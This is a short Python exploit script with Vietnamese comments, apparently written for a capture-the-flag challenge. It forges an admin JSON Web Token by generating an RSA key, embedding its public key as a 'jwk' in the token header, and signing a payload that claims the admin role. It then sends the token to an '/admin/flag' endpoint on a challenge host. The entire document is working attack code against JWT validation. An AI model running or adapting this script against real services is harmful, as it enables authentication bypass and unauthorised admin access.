import jwt
import json
import base64
import requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

# 1. Tạo cặp khóa RSA riêng để inject
key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
private_pem = key.private_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PrivateFormat.TraditionalOpenSSL,
    encryption_algorithm=serialization.NoEncryption()
)
public_key = key.public_key()
numbers = public_key.public_numbers()

# 2. Tạo định dạng JWK cho Header
n = base64.urlsafe_b64encode(numbers.n.to_bytes((numbers.n.bit_length() + 7) // 8, 'big')).decode('utf-8').rstrip('=')
e = base64.urlsafe_b64encode(numbers.e.to_bytes((numbers.e.bit_length() + 7) // 8, 'big')).decode('utf-8').rstrip('=')

header = {
    "alg": "RS256",
    "jwk": {
        "kty": "RSA",
        "n": n,
        "e": e,
        "alg": "RS256",
        "use": "sig"
    },
    "kid": "any-key-id" 
}

# 3. Giả mạo Payload Admin
payload = {
    "sub": "admin",
    "role": "admin",
    "iat": 1715874929,
    "exp": 1815874929
}

# 4. Ký Token và gửi request
forged_jwt = jwt.encode(payload, private_pem, algorithm='RS256', headers=header)
print(f"Admin JWT: {forged_jwt}")

# Gửi tới admin/flag kèm X-AES-Profile (bước cuối cùng cần giải mã rule AES)
r = requests.get('http://gateway.sanchoi.iahn.hanoi.vn:30038/admin/flag', 
                  headers={'Authorization': f'Bearer {forged_jwt}', 'X-AES-Profile': 'CHECK_RULE_AES'})
print(f"Status: {r.status_code}")